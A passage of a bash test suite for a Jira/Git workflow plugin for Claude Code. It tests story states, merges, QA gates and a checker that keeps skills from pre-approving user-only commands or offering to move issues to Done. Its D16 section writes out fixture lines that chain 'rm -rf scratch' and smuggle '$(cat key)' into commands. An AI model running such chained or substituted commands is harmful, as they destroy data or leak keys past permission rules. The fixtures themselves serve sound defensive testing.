  is "14. JSW-92 entry, $cmd: unknown, wrong secret, a conversation, an app run, another key's, another command's, used: each refused" \
    "$(for o in "$o1" "$o2" "$o3" "$o4" "$o5" "$o6" "$o7"; do printf '%s:%s ' "$(field "$o" exit)" "$(printf '%s\n' "$o" | grep -c '^entry=')"; done)" \
    "1:0 1:0 1:0 1:0 1:0 1:0 1:0 "
  is "  …the reasons: unknown, secret, a conversation, an app run, another key, another command, used" \
    "$(printf '%s\n' "$o1" | grep -c 'unknown to the app') $(printf '%s\n' "$o2" | grep -c "secret doesn't match") $(printf '%s\n' "$o3" | grep -c "conversation's call") $(printf '%s\n' "$o4" | grep -c 'inside an app run') $(printf '%s\n' "$o5" | grep -c "XX-99's, not $k's") $(printf '%s\n' "$o6" | grep -c "is $other, not $cmd") $(printf '%s\n' "$o7" | grep -c 'was used')" \
    "1 1 1 1 1 1 1"
done
is "  …and nothing changed on the story" "$(rpo "$MAIN" story XX-60 --role reviewer)" "$before"
contract_is user-entry dismiss-used "$(printf '%s\n' "$(ctl entry 90 XX-60 dismiss user s90; ctl entry-used 90; ue "$MAIN" 90 s90 dismiss XX-60 --finding "$F2" --reason r --role reviewer)" | grep -v '^repos:')"
# each confirmed: it runs, entry= first
ctl entry 41 XX-60 dismiss user s41; out=$(ue "$MAIN" 41 s41 dismiss XX-60 --finding "$F2" --reason "not this story's" --role reviewer)
is "14. JSW-92 entry, dismiss confirmed: the finding dismissed, the entry named first" \
  "$(printf '%s\n' "$out" | head -1) $(field "$out" dismissed) $(field "$out" exit)" "entry=41 user $F2 0"
contract_is user-entry dismiss "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/XX-60/XX-40/; s/=$F2$/=10231/; s/^comment=.*/comment=10250/")"
ctl entry 43 XX-60 override user s43; out=$(ue "$MAIN" 43 s43 record qa override XX-60 --reason "a staging account is missing" --role reviewer)
is "14. JSW-92 entry, override confirmed: jsw/qa success on the story's head, the reason on the story" \
  "$(printf '%s\n' "$out" | head -1) $(field "$out" recorded | cut -d' ' -f1,3) $(field "$out" exit)" "entry=43 user parent success 0"
contract_is user-entry override "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/XX-60/XX-40/; s/$(tip parent "$QSB" | cut -c1-12)/89abcdef0123/; s/^comment=.*/comment=10251/")"
ctl entry 44 XX-60 release-hold user s44; out=$(ue "$MAIN" 44 s44 release-hold XX-60 --reason stopped --role reviewer)
is "14. JSW-92 entry, release-hold confirmed: nothing held, said" "$(printf '%s\n' "$out" | head -1) $(field "$out" hold) $(field "$out" exit)" "entry=44 user none 0"
contract_is user-entry release-hold "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/XX-60/XX-40/")"
ctl entry 45 XX-62 relink user s45; out=$(ue "$MAIN" 45 s45 relink XX-62 --add XX-61 --role reviewer)
is "14. JSW-92 entry, relink confirmed: the link added" "$(printf '%s\n' "$out" | head -1) $(field "$out" link) $(field "$out" exit)" "entry=45 user added XX-61 0"
contract_is user-entry relink "$(printf '%s\n' "$out" | grep -v '^repos:' | sed 's/XX-62/XX-44/; s/XX-61/XX-50/')"
ctl entry 46 XX-60 land user s46; out=$(ue "$MAIN" 46 s46 merge XX-60 --land --role reviewer)
is "14. JSW-92 entry, land confirmed: it runs past the entry (story=, its QA gate read: the override)" \
  "$(printf '%s\n' "$out" | head -2 | tr '\n' ' ')$(field "$out" qa)" "entry=46 user story=XX-60 override"
qa_world j13; qsetenv JST_QA required
F1=$( (cd "$QWT" && JSW_RUN=700 bash "$P/repos.sh" record finding XX-60 --text "the total is wrong" --role reviewer 2>/dev/null) | sed -n 's/^finding=\([0-9]*\) .*/\1/p')
(cd "$QWT" && JSW_RUN=701 bash "$P/repos.sh" record qa failed --role reviewer >/dev/null 2>&1)
ctl entry 42 XX-60 confirm-fixes user s42; out=$(ue "$MAIN" 42 s42 fixes XX-60 --role reviewer)
is "14. JSW-92 entry, confirm-fixes confirmed: the round's fixes feature, the open finding in it" \
  "$(printf '%s\n' "$out" | head -1) $(field "$out" fixes | cut -d' ' -f2) $(field "$out" findings) $(field "$out" exit)" "entry=42 user created $F1 0"
contract_is user-entry confirm-fixes "$(printf '%s\n' "$out" | grep -v '^repos:' | sed "s/XX-60/XX-40/; s/$(field "$out" fixes | cut -d' ' -f1)/XX-46/; s/^findings=.*/findings=10240/; s/^comment=.*/comment=10252/")"

# --- D16: no skill pre-approves user.sh; no "move to Done?" question anywhere -------------------------------------------
SK="$ROOT/plugins/jira-sdlc/skills"
# Every command a skill's blocks run is one its allowed-tools pre-approves, as Claude Code 2.1.339 matches it (probed,
# round 2: the literal text, each part of a compound command, never a variable in the script path, a variable set in the
# same command, a heredoc, a redirection, a subshell or a loop), and no rule matches a user.sh call, in any literal form,
# through its arguments included (scripts/lib/skill_allow_check.py: one line per problem).
is "14. D16: every command in every skill is pre-approved by its own allowed-tools (no bare Bash), and none pre-approves user.sh" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$SK")" ""
# The stack plugin's skills too (JSW-137): /stack:build's routine steps are its scripts' literal calls, so a block of
# theirs that would stop for a prompt fails here.
is "14. D16: every command in every stack plugin skill is pre-approved by its own allowed-tools" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$ROOT/plugins/stack/skills")" ""
mkdir -p "$LAB/allow-old/lead"
printf -- '---\nname: lead\nallowed-tools: Bash(bash *jsw.sh*), Bash(bash *repos.sh*)\n---\n```bash\nbash "$JSW" whoami\n```\n' > "$LAB/allow-old/lead/SKILL.md"
is "  …the check bites: round 1's lead (bash \"\$JSW\" whoami unapproved, *jsw.sh* and *repos.sh* approving user.sh calls)" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-old" | sed 's/:.*//; s/ pre-approves.*//' | sort | uniq -c | awk '{ print $1 }' | paste -sd' ' -)" 3
# Round 3: every user.sh verb, read off user.sh's own dispatch (`<verb>) JSW_USER_SH=1 exec bash "$R" <repos.sh verb> …`),
# never a list kept here: a rule pre-approving one of them, as user.sh or as the repos.sh call it makes, is caught.
UX='${CLAUDE_PLUGIN_ROOT}/skills/_shared/scripts/posix'
UVERBS=$(sed -n 's/^ *\([a-z-]*\)) *JSW_USER_SH=1 exec bash "\$R" \([a-z -]*[a-z]\) "\$KEY".*/\1|\2/p' "$P/user.sh")
is "  …user.sh's verbs, as its dispatch has them, are its usage's ($(printf '%s\n' "$UVERBS" | cut -d'|' -f1 | paste -sd' ' -))" \
  "$(printf '%s\n' "$UVERBS" | cut -d'|' -f1 | sort | paste -sd' ' -)" \
  "$(sed -n 's/^#\( *Usage:\)\{0,1\} *bash user\.sh \([a-z-]*\) .*/\2/p' "$P/user.sh" | sort | paste -sd' ' -)"
rm -rf "$LAB/allow-verbs"; n=0
while IFS='|' read -r v rv; do
  n=$((n + 1)); mkdir -p "$LAB/allow-verbs/u$n" "$LAB/allow-verbs/r$n"
  printf -- '---\nname: u%s\nallowed-tools: Bash(bash "%s/user.sh" %s *)\n---\n' "$n" "$UX" "$v" > "$LAB/allow-verbs/u$n/SKILL.md"
  printf -- '---\nname: r%s\nallowed-tools: Bash(JSW_USER_SH=1 bash "%s/repos.sh" %s *)\n---\n' "$n" "$UX" "$rv" > "$LAB/allow-verbs/r$n/SKILL.md"
done <<< "$UVERBS"
is "  …a rule pre-approving any one user.sh verb ($n), or the repos.sh call it makes, is caught: each skill named" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-verbs" | grep ' pre-approves a user.sh call' | cut -d: -f1 | sort -u | wc -l | tr -d ' ')" "$((2 * n))"
# …and command substitution ($( ), backticks, <( )) is never pre-approved, quoted or not, and a single & separates
# commands as ; does (each part must match its own rule): one line each, whatever the rules.
rm -rf "$LAB/allow-subst"; mkdir -p "$LAB/allow-subst/s"
{ printf -- '---\nname: s\nallowed-tools: Bash(bash "%s/repos.sh" *), Bash(diff *)\n---\n```bash\n' "$UX"
  printf 'bash "%s/repos.sh" next $(cat key)\n' "$UX"
  printf 'bash "%s/repos.sh" next `cat key`\n' "$UX"
  printf 'bash "%s/repos.sh" next "`cat key`"\n' "$UX"
  printf 'diff <(bash "%s/repos.sh" list) list.txt\n' "$UX"
  printf 'bash "%s/repos.sh" next XX-1 & rm -rf scratch\n' "$UX"
  printf 'bash "%s/repos.sh" next XX-2 2>&1 && bash "%s/repos.sh" next XX-3\n' "$UX" "$UX"   # 2>&1 and && aren't a single &
  printf '```\n'; } > "$LAB/allow-subst/s/SKILL.md"
is "  …\$( ), backticks (bare and quoted), <( ) refused; after a single &, the next command must match its own rule" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-subst" | sed 's/^s: //; s/: .*//' | sort | uniq -c | sed 's/^ *//' | paste -sd';' -)" \
  "1 no rule matches;4 refused (a command substitution)"
# A skill that offers Windows pre-approves its one form, for pwsh and powershell 5.1, and names it (round 3: only the
# executor named it, and jira-task-qa offered Windows with no rule for it)
rm -rf "$LAB/allow-win"; mkdir -p "$LAB/allow-win/w"
printf -- '---\nname: w\nallowed-tools: Bash(pwsh -NoProfile -File "%s/win/*)\n---\nPOSIX (`…/posix/X.sh`) or Windows (`…/win/X.ps1`).\n' "${UX%/posix}" > "$LAB/allow-win/w/SKILL.md"
is "  …a skill offering Windows without the powershell rule or the form named: both said" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-win" | sed 's/^w: offers Windows but //; s/ .*//' | paste -sd' ' -)" "doesn't never"
# JSW-115: Windows rules naming their scripts name the POSIX rules' scripts, one by one (a win/ twin where there is one),
# for pwsh and for powershell alike; jira-task-qa's win/* pre-approved gh.ps1, which its POSIX rules don't.
WX="${UX%/posix}/win"
rm -rf "$LAB/allow-win2"; mkdir -p "$LAB/allow-win2/w"
printf -- '---\nname: w\nallowed-tools: Bash(bash "%s/jira.sh" *), Bash(bash "%s/pr_base.sh" *), Bash(bash "%s/repos.sh" *), Bash(pwsh -NoProfile -File "%s/jira.ps1" *), Bash(pwsh -NoProfile -File "%s/gh.ps1" *), Bash(powershell -NoProfile -File "%s/jira.ps1" *)\n---\nWindows (`…/win/X.ps1`): `pwsh -NoProfile -File "%s/<X>.ps1" …`.\n' \
  "$UX" "$UX" "$UX" "$WX" "$WX" "$WX" "$WX" > "$LAB/allow-win2/w/SKILL.md"
is "  …Windows rules that aren't the POSIX ones' twins: gh.ps1 extra, pr_base.ps1 missing, per shell (repos.sh has no twin)" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-win2" | sed -n 's/^w: Windows rules aren.t the POSIX rules. twins //p' | paste -sd'|' -)" \
  "(pwsh): extra gh; missing pr_base|(powershell): missing pr_base"
is "14. jira-task-qa's Windows rules name its scripts, never win/* (JSW-115: it pre-approved gh.ps1)" \
  "$(grep '^allowed-tools:' "$SK/jira-task-qa/SKILL.md" | grep -c 'scripts/win/\*')" 0
# JSW-115: the legacy prefix spelling, Bash(X:*), is read as Claude Code reads it, X *: Bash(bash:*) passed the check.
rm -rf "$LAB/allow-legacy"; mkdir -p "$LAB/allow-legacy/l"
printf -- '---\nname: l\nallowed-tools: Bash(bash:*)\n---\n' > "$LAB/allow-legacy/l/SKILL.md"
is "  …Bash(bash:*), the legacy prefix spelling of bash *, is caught pre-approving user.sh" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-legacy" | grep -c '^l: Bash(bash:\*) pre-approves a user.sh call')" 1
# JSW-115: the _shared docs a skill names (`../_shared/<doc>.md`) are checked against that skill's rules, their blocks and
# their inline `bash "…"` calls: their S=…; bash "$S/…" form prompted in every skill that followed one. A reference doc
# (a `<!-- skill-allow-check: reference … -->` line) and a block marked `<!-- skill-allow-check: not run … -->` on the
# last non-blank line above its fence (canonical markdown puts a blank line between) are skipped.
rm -rf "$LAB/allow-shared"; mkdir -p "$LAB/allow-shared/d" "$LAB/allow-shared/_shared"
printf -- '---\nname: d\nallowed-tools: Bash(bash "%s/repos.sh" *)\n---\nFollow `../_shared/doc.md`, then `../_shared/ref.md`.\n' "$UX" > "$LAB/allow-shared/d/SKILL.md"
{ printf '# doc\n\n```bash\nS="%s"\nbash "$S/repos.sh" next XX-1\n```\n\n' "$UX"
  printf 'Then `bash "$S/repos.sh" sync`, or `bash "%s/repos.sh" push`.\n\n' "$UX"
  printf '<!-- skill-allow-check: not run (an example) -->\n\n```bash\nbash "$S/repos.sh" cut XX-1\n```\n'; } > "$LAB/allow-shared/_shared/doc.md"
printf '<!-- skill-allow-check: reference (examples) -->\n\n```bash\nbash "$S/repos.sh" next XX-1\n```\n' > "$LAB/allow-shared/_shared/ref.md"
is "  …a _shared doc a skill names is checked by its rules: S=… unmatched, \$S/ refused in a block and inline; reference and not-run skipped" \
  "$(python3 "$ROOT/scripts/lib/skill_allow_check.py" "$LAB/allow-shared" | sed 's#^d: _shared/doc\.md: ##; s/: .*//' | sort | uniq -c | sed 's/^ *//' | paste -sd';' -)" \
  "1 no rule matches;2 refused (a variable)"
# Any wording (round 2: "ends by offering to move approved issues to Done" got past a question-mark grep): a clause that
# offers, asks, proposes, moves or transitions to Done, unless it says it never does or that it is the user's. Read in
# the lifecycle skills and the review report whole, and in every skill's description (the lead's away boxes and
# jst-install's workflow smoke test name the move legitimately in their bodies).
nodone() { LC_ALL=C.UTF-8 grep -rnoiE --include=SKILL.md --include=review-report.md \
    -e '[^.;:—]*(offer|ask|propos|prompt|suggest)[a-z]*[^.;]{0,60}(\bDone\b|<STATUS_DONE>)[^.;]*' \
    -e '[^.;:—]*(move|moving|transition)[a-z]*[^.;]{0,60}\bto `?"?(Done\b|<STATUS_DONE>)[^.;]*' "$@" \
  | LC_ALL=C.UTF-8 grep -viE ':[0-9]+:.*(never|is yours|is the user.s|are the user.s|the (user|human) moves|no skill)'; }
rm -rf "$LAB/descs"; for f in "$SK"/*/SKILL.md; do
  mkdir -p "$LAB/descs/$(basename "$(dirname "$f")")"; grep '^description:' "$f" > "$LAB/descs/$(basename "$(dirname "$f")")/SKILL.md"; done
is "14. D9: no skill offers or asks to move an issue to Done, in any wording or its description, and none moves it there" \
  "$(nodone "$SK"/jira-task-*/SKILL.md "$SK/_shared/templates/review-report.md" "$LAB/descs" | sed "s#^$LAB/descs/##" | cut -c1-140)" ""
mkdir -p "$LAB/descs-old/jira-task-reviewer"
echo 'description: Reviews the pull requests. Never merges, never lands; ends by offering to move approved issues to Done.' > "$LAB/descs-old/jira-task-reviewer/SKILL.md"
is "  …the check bites: round 1's reviewer description is caught" "$(nodone "$LAB/descs-old" | wc -l | tr -d ' ')" 1
}

# --- helpers more than one section uses (round 3 of JSW-91: any section runs alone, CHECK_MACHINE_ONLY) -------------
nx() { local k="$1" f; shift; OUT=$(rpo "$MAIN" next "$k" --role reviewer); [ $# -gt 0 ] || set -- state action who
       for f; do printf '%s\n' "$(field "$OUT" "$f")"; done | paste -sd' ' -; }
lockref() { # lockref <story> <age in s> — someone else's lock on origin
  local c; c=$(printf 'jsw lock %s\nholder=someone@elsewhere pid 1\nsince=%s\n' "$1" "$(( $(date +%s) - $2 ))" | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
  git --git-dir "$R/parent.git" update-ref "refs/jsw/lock/$1" "$c"; }
record_of() { python3 - "$FAKE_STATE/gh.json" "$1" <<'PY'
import json, sys
st = json.load(open(sys.argv[1])); s = [r for r in st["statuses"].get(sys.argv[2], []) if r["context"] == "jsw/review"][-1]
print(f"context={s['context']}\nstate={s['state']}\ndescription={s['description']}\ncreator={'bot' if s.get('creator', st['viewer']) == st['viewer'] else 'other'}")
PY
}
lab() { rp "$MAIN" land "$1" --role reviewer; }
failing() { local g="$1" rc; shift; FAKE_GIT_FAIL="$g"; export FAKE_GIT_FAIL; "$@"; rc=$?; unset FAKE_GIT_FAIL; return "$rc"; }   # failing <glob> <cmd…>
rf() { rp "$MAIN" refresh "$@" --role executor; }
# assignee_of <KEY> — the account the fake Jira has it assigned to (none when nobody); the executor's is acct:e@example.invalid
assignee_of() { python3 -c "import json; print(json.load(open('$FAKE_STATE/jira.json'))['issues'].get('$1', {}).get('assignee') or 'none')"; }
nrefresh() { python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Refresh: ')))"; }
did() { printf '%s\n' "$1" | awk '/^did=/ && !/^did=jira / { print $1, $2, $3 ($3 == "refresh-feature" ? " " $4 : "") }'; }
review_desc() { record_of "$1" | sed -n 's/^description=//p'; }
story_at_landing() { # the story past its QA gate, approved, its member PR merged (M20)
  rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
  push_change app feature/XX-41-the-first README.md first >/dev/null
  ctl pr acme/app 12 feature/XX-41-the-first "$SB"; ctl status "$(tip app feature/XX-41-the-first)" jsw/review success "v1 approved · reviewer · run app:1"
  ctl merge acme/app 12 >/dev/null; land_merge XX-41
  for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
  ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
  for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/review success "v1 approved · reviewer · run app:3"; done
  M20=$(ctl merge acme/app 20); }
okd() { ctl status "$1" jsw/review success "v1 approved · reviewer · run app:1"; }
intent() { local c; c=$(printf 'jsw created XX-80\n\ncreating=refresh-XX-80-%s %s\n' "${DEV:0:12}" "$1" | git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)")
  git --git-dir "$R/parent.git" update-ref refs/jsw/created/XX-80 "$c"; }
nrefresh() { python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Refresh: ')))"; }
nfx() { python3 -c "import json; print(sum(1 for i in json.load(open('$FAKE_STATE/jira.json'))['issues'].values() if i['summary'].startswith('Refresh: ')))"; }
_gitfail() { cp "$BIN/git" "$LAB/git.orig"   # every git call matching the case pattern fails, until gitok
  { printf '#!/usr/bin/env bash\ncase " $* " in %s) echo "fatal: injected" >&2; exit 128 ;; esac\n' "$1"; sed 1d "$LAB/git.orig"; } > "$BIN/git"; }
_gitfail_nth() { cp "$BIN/git" "$LAB/git.orig"; : > "$LAB/nth"   # only the k-th matching call fails
  { printf '#!/usr/bin/env bash\ncase " $* " in %s) echo x >> "%s"; [ "$(wc -l < "%s")" -ne %s ] || { echo "fatal: injected" >&2; exit 128; } ;; esac\n' "$1" "$LAB/nth" "$LAB/nth" "$2"; sed 1d "$LAB/git.orig"; } > "$BIN/git"; }
gitok() { cp "$LAB/git.orig" "$BIN/git"; }
gitcheck() { "$BIN/git" --version >/dev/null 2>&1 || no "the failing git can't run at all: the test it serves passes for nothing"; }
gitfail() { _gitfail "$@"; gitcheck; }
gitfail_nth() { _gitfail_nth "$@"; gitcheck; }
one_in() { ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40
  rp "$MAIN" cut XX-40 --role assigner --add "${1:-app}" >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
  push_change app $V41 first.txt first >/dev/null; ctl pr acme/app 12 $V41 $VSB; okd "$(tip app $V41)"; ctl merge acme/app 12 >/dev/null; land_merge XX-41; }
vworld() { git --git-dir "$R/parent.git" for-each-ref --format='%(refname) %(objectname)' refs/heads
           git --git-dir "$R/app.git" for-each-ref --format='%(refname) %(objectname)' refs/heads; nfx; }

# --- 3. the contracts, in a workspace with one member (app) ------------------------------------------------------
if section 3; then
echo "3. the contracts: repos-next and repos-story, from the real script"
mkworld w1 app
ctl issue XX-5 Task "The fix"
ctl issue XX-40 Story "The story"
ctl issue XX-41 Subtask "The first" XX-40
ctl issue XX-42 Subtask "The second" XX-40; ctl links XX-42 XX-41
ctl issue XX-43 Subtask "The other" XX-40
ctl issue XX-44 Subtask "The last" XX-40; ctl links XX-44 XX-42 XX-43
setenv JST_CI_REQUIRED app:ci.yml; setenv JST_CI_REQUIRED_FEATURES app:ci.yml
SB=feature/XX-40-the-story

out=$(rpo "$MAIN" next XX-40 --role reviewer)
is "next: a story with no branch is planned, cut by the script" "$(field "$out" state) $(field "$out" action) $(field "$out" who)" "planned cut script"
out=$(rp "$MAIN" cut XX-40 --role assigner --add app); is "cut: the story's branch in the root and app (the old cut, the assigner's)" "$(field "$out" cut) $(field "$out" members)" "XX-40 app"
out=$(rp "$MAIN" advance XX-40 --role assigner)
is "advance: cuts every ready feature (branch, worktree, members), none blocked" "$(printf '%s\n' "$out" | grep '^did=' | grep -v '^did=jira ' | cut -d' ' -f1-3)" \
  "$(printf 'did=cut XX-41 feature/XX-41-the-first\ndid=cut XX-43 feature/XX-43-the-other')"
is "  …XX-43's worktree has app on its branch, cut from the story's" \
  "$(git -C "$WT/worktree-XX-43/app" branch --show-current) $(git -C "$WT/worktree-XX-43/app" rev-parse HEAD)" "feature/XX-43-the-other $(tip app "$SB")"
is "  …and says what remains, and for whom" "$(printf '%s\n' "$out" | grep '^remains=XX-41')" "remains=XX-41 in-progress execute model"
is "  …the lock is released" "$(git --git-dir "$R/parent.git" for-each-ref refs/jsw | wc -l | tr -d ' ')" 0
out=$(rp "$MAIN" advance XX-40 --role assigner)
is "advance: again — idempotent, nothing to cut" "$(printf '%s\n' "$out" | grep -c '^did=')" 0

# XX-41: its work in app, its PR into the story's branch merged, the workspace's pointer landed.
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"
M12=$(ctl merge acme/app 12)
land_merge XX-41
contract_run repos-next feature-ready rpc "$MAIN" next XX-42 --role executor

# XX-43 in review; a finding on the story; development moves.
push_change app feature/XX-43-the-other core/models.py story >/dev/null
H13=$(sha40 456789abcdef); ctl pr acme/app 13 feature/XX-43-the-other "$SB" "$H13"; ctl run acme/app "$H13" ci.yml completed success
ctl comment XX-40 10231 "Finding: the settings page shows no hint for an empty list"
push_change app development dev.txt moved >/dev/null
contract_run repos-story collecting rpc "$MAIN" story XX-40 --role reviewer
contract_run repos-next story-collecting rpc "$MAIN" next XX-40 --role reviewer
reads; rpo "$MAIN" story XX-40 --role reviewer >/dev/null
R4="$(count 'gh acme/parent graphql') $(count 'gh acme/app graphql') $(count 'jira GET /search/jql') $(count 'jira GET /issue/XX-40/comment') $(count 'git fetch')"
is "a story read: one GraphQL query per repo, one Jira search, its comments, one fetch per repo (4 features)" "$R4" "1 1 1 1 2"
ctl prset acme/app 13 last_oid "$(sha40 999)"
contract_run repos-story unknown rpc "$MAIN" story XX-40 --role reviewer
ctl prset acme/app 13 last_oid ""

# XX-44 cut by hand ahead of its blockers: the executor's guard fires (the audit's first bug).
push_change parent feature/XX-44-the-last README.md early "$SB" >/dev/null
contract_run repos-next feature-blocked rpc "$MAIN" next XX-44 --role executor

# XX-43 meets XX-41 in the story's branch: a real conflict, from in-review.
push_change app feature/XX-43-the-other README.md other >/dev/null
contract_run repos-next conflict rpc "$MAIN" next XX-43 --role executor
resolve_merge app feature/XX-43-the-other "$SB" README.md "first and other"
out=$(rpo "$MAIN" next XX-43 --role executor)
is "the conflict resolved by hand: back to in-review" "$(field "$out" state) $(field "$out" from)" "in-review -"

# XX-5, a single issue across the root and app.
# Its root's own work has its own PR (#4), in the set, merged last, after the lander (JSW-88, item 168).
push_change parent feature/XX-5-the-fix .keep fix >/dev/null
push_change app feature/XX-5-the-fix fix.txt fix >/dev/null
H11=$(sha40 0123456789ab); ctl pr acme/app 11 feature/XX-5-the-fix development "$H11"; ctl run acme/app "$H11" ci.yml completed success
ctl pr acme/parent 4 feature/XX-5-the-fix development
contract_run repos-next single-in-review rpc "$MAIN" next XX-5 --role reviewer
push_change app development dev.txt "moved again" >/dev/null
ctl status "$H11" jsw/review success "v1 approved · reviewer · run app:412"
ctl status "$(tip parent feature/XX-5-the-fix)" jsw/review success "v1 approved · reviewer · run app:412"
contract_run repos-next single-approved rpc "$MAIN" next XX-5 --role reviewer
ctl set acme/app errors "Something went wrong while executing your query."
contract_run repos-next unknown rpc "$MAIN" next XX-5 --role reviewer
contract_run repos-land unknown rpc "$MAIN" land XX-5 --role reviewer
ctl set acme/app errors ""
contract_run repos-land nothing rpc "$MAIN" land XX-5 --role reviewer
M11=$(ctl merge acme/app 11)
contract_run repos-next landing rpc "$MAIN" next XX-5 --role reviewer
contract_run repos-land landed rpc "$MAIN" land XX-5 --role reviewer
L5=$(tip parent feature/XX-5-the-fix)
contract_run repos-next merging rpc "$MAIN" next XX-5 --role reviewer
contract_run repos-land check-lander rpc "$MAIN" land --check --commit "$L5"
ctl merge acme/parent 4 >/dev/null
contract_run repos-next merged rpc "$MAIN" next XX-5 --role reviewer
contract_run repos-next not-an-issue rpc "$MAIN" next XX-404 --role reviewer
contract_run repos-story not-a-story rpc "$MAIN" story XX-5 --role reviewer

# The story waits: XX-42 Done with nothing merged, XX-44 re-linked to an issue outside the story.
ctl jstatus XX-42 Done
ctl merge acme/app 13 >/dev/null
land_merge XX-43   # XX-41's landing moved app's pointer on the story's branch too: the lander merges it in
ctl issue XX-50 Task "Outside"; ctl links XX-44 XX-50
ctl comment XX-40 10232 "Finding dismissed: 10231 the hint ships with XX-43"
contract_run repos-story waiting rpc "$MAIN" story XX-40 --role reviewer

# XX-42 and XX-44 taken out of the story; QA required; development conflicts with the story: a refresh feature.
ctl issue XX-42 Task "The second"; ctl issue XX-44 Task "The last"; ctl links XX-44
setenv JST_QA required
# development (the workspace's: what it records for app, which a refresh merges) conflicts with the story in app
pointer development app "$(push_change app development core/models.py dev)"
ctl issue XX-45 Subtask "Refresh: development into the story" XX-40
reads; rpo "$MAIN" story XX-40 --role reviewer >/dev/null
is "  …the same reads with 3 features as with 4" \
  "$(count 'gh acme/parent graphql') $(count 'gh acme/app graphql') $(count 'jira GET /search/jql') $(count 'jira GET /issue/XX-40/comment') $(count 'git fetch')" "$R4"
rpo "$MAIN" advance XX-40 --role assigner >/dev/null
contract_run repos-story refresh-feature rpc "$MAIN" story XX-40 --role reviewer

# The refresh feature resolved and merged; the story is current: QA, round 1 failed.
resolve_merge app feature/XX-45-refresh-development-into-the-story development core/models.py "story and dev"
ctl pr acme/app 14 feature/XX-45-refresh-development-into-the-story "$SB"; M14=$(ctl merge acme/app 14)
# Its executor refreshed the root too (development merged in, the pointer conflict resolved): the root's own PR.
pointer feature/XX-45-refresh-development-into-the-story app "$(tip app feature/XX-45-refresh-development-into-the-story)" development
ctl pr acme/parent 24 feature/XX-45-refresh-development-into-the-story "$SB"
land_merge XX-45
git -C "$MAIN" fetch -q origin; git -C "$MAIN" branch -q -f "$SB" "$(git -C "$MAIN" rev-list --max-parents=0 HEAD | head -1)"
out=$(rp "$MAIN" advance XX-40 --role reviewer)
is "advance: the story's worktree for QA, from origin's story branch, not the stale local one (the audit's third bug)" \
  "$(git -C "$WT/worktree-XX-40" rev-parse HEAD)" "$(tip parent "$SB")"
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa failure "v1 failed · round 1 · run app:415"; done
ctl comment XX-40 10240 "Finding: QA round 1, plan XX-43 step 4: the saved filter is lost on reload"
contract_run repos-story failed rpc "$MAIN" story XX-40 --role reviewer

# The user confirmed a fixes feature; it merges; round 2 passes; the story's own PR opens, then its approval.
ctl issue XX-46 Subtask "Fixes: round 1" XX-40
rpo "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app feature/XX-46-fixes-round-1 filter.txt kept >/dev/null
ctl pr acme/app 15 feature/XX-46-fixes-round-1 "$SB"; M15=$(ctl merge acme/app 15)
land_merge XX-46
ctl comment XX-40 10241 "Finding dismissed: 10240 fixed by XX-46"
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 2 · run app:416"; done
H20=$(sha40 abcdef012345); ctl pr acme/app 20 "$SB" development "$H20"; ctl run acme/app "$H20" ci.yml completed success
H30=$(tip parent "$SB"); ctl pr acme/parent 30 "$SB" development "$H30"   # the root's story branch: its landings, a real head (a
# head git doesn't have can't be read as a lander commit or not: unknown, JSW-104)
contract_run repos-story qa-passed rpc "$MAIN" story XX-40 --role reviewer
ctl status "$H20" jsw/review success "v1 approved · reviewer · run app:417"; ctl status "$H30" jsw/review success "v1 approved · reviewer · run app:417"
contract_run repos-next story-approved rpc "$MAIN" next XX-40 --role reviewer

# --- a workspace with two members: half merged --------------------------------------------------------------------
mkworld w2 app server
ctl issue XX-5 Task "The fix"
setenv JST_CI_REQUIRED "app:ci.yml server:ci.yml"
push_change app feature/XX-5-the-fix fix.txt fix >/dev/null; push_change server feature/XX-5-the-fix fix.txt fix >/dev/null
H11=$(sha40 0123456789ab); H7=$(sha40 fedcba987654)
ctl pr acme/app 11 feature/XX-5-the-fix development "$H11"; ctl pr acme/server 7 feature/XX-5-the-fix development "$(sha40 77)"
ctl status "$H11" jsw/review success "v1 approved · reviewer · run app:412"; ctl status "$(sha40 77)" jsw/review success "v1 approved · reviewer · run app:412"
ctl run acme/app "$H11" ci.yml completed success
out=$(rpo "$MAIN" next XX-5 --role reviewer)
is "two members, both approved: merge both, then land" "$(field "$out" state) $(field "$out" reason)" \
  "approved a jsw/review success covers every head: merge app#11 and server#7, then land; CI pending on server#7 (ci.yml not started): merge once it's green"
ctl merge acme/app 11 >/dev/null
out=$(rpo "$MAIN" next XX-5 --role reviewer)
is "one merged, the other still covered: merging" "$(field "$out" state) $(field "$out" action) $(field "$out" who)" "merging merge user"
ctl pr acme/server 7 feature/XX-5-the-fix development "$H7"; ctl run acme/server "$H7" ci.yml in_progress
contract_run repos-next stopped rpc "$MAIN" next XX-5 --role reviewer
